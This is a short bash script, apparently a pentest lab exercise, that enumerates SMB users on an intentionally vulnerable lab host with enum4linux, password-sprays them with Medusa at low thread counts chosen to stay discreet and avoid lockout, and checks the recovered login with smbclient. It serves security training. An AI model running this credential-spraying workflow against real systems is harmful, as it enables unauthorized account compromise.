#!/usr/bin/env bash
#
# Scenario 3 - SMB password spraying with Medusa + enum4linux enumeration
# Lab only: isolated host-only network, intentionally vulnerable target.
#
set -euo pipefail

TARGET="192.168.56.101"
SMB_USERS="smb_users.txt"
SPRAY="senhas_spray.txt"

# 1. Enumerate users over SMB (save output to a file)
enum4linux -a "$TARGET" | tee enum4_output.txt

#    From the "users" section of enum4_output.txt, build smb_users.txt.
#    Quick extraction:
#    enum4linux -U "$TARGET" | grep 'user:' | cut -d'[' -f2 | cut -d']' -f1 > smb_users.txt

# 2. Password spraying: few passwords, many users (-t 2 = discreet, avoids lockout)
medusa -h "$TARGET" -U "$SMB_USERS" -P "$SPRAY" -M smbnt -t 2 -T 50

# 3. Validate the access by listing the shares with the credential found
smbclient -L //"$TARGET" -U msfadmin
